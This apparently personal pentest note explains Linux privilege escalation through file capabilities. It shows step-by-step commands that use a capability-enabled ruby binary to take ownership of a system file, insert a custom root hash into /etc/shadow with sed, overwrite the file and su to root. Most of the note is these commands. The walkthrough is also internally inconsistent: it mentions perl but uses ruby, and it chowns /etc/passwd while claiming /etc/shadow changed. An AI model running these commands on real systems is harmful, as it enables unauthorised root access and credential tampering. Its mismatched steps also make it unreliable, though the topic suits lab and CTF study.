# ROOT Access via Capabilities:

unlike the regular privileges which are atomic (all or nothing), eg. root user has privileges while a normal user does not, the capabilities feature allows the users to have privileges for some specific processes.

for instance take a process with cap_setuid → Can ONLY change UID (no other root powers). this cap_setuid can be exploited by setting the uid to 0 (root).

here the perl interpreter has the cap_setuid+ep capability set. lets use a one-liner from GTFObins to exploit it.

`NOTE: Most of the privesc scenarios with capabilities can be done with oneliners from GTFOBins`

![image](https://github.com/realatharva15/attack_flow/blob/main/images/rubycap.png)

lets say this example where we found a capabilities on /usr/local/bin/ruby. what we can do is that we can use it to change the file permissions of the /etc/shadow file and change the root's hash to our own custom hash in order to get the root access.

```bash
/usr/local/bin/ruby -e 'require "fileutils"; FileUtils.chown(33, 33, "/etc/passwd")'
```
now using `ls -la /etc/shadow` we find out that the permissions of the /etc/shadow file has been changed.

![image2](https://github.com/realatharva15/attack_flow/blob/main/images/etcpasswd.png)

now we simply generate a custom hash on our kali machine and then edit the file. 

```bash
mkpasswd -m sha-512 newpassword
#copy the generated hash (the plaintext password is newpassword)
```

first of all, we make a temporary file which is a copy of the orignal /etc/shadow file in order to make changes to it. we will later replace this file with the orignal /etc/shadow file. 

```bash
cp /etc/shadow /tmp/shadow.new
```

now put the newly generated password hash in the temporary file.

```bash
sed -i 's#^root:[^:]*:#root:$6$Q59tqleo/8LlaiuW$YTaAKOgpKdN0UMJ7/KABOOFatTZXq5igsLbWT4CCPEaUMlRISHUw0cih3fmDCM7VTKR7SnBWEpDpYCLngpfOs/:#' /tmp/shadow.new
```
now we can replace the contents of the orignal /etc/shadow file with the temporary file which contains our new password.

```bash
cat /tmp/shadow.new > /etc/shadow
```

now we can simply log into user root with the password `newpassword`

```bash
su root
#enter password as newpassword
```

![image3](https://github.com/realatharva15/attack_flow/blob/main/images/root.png)
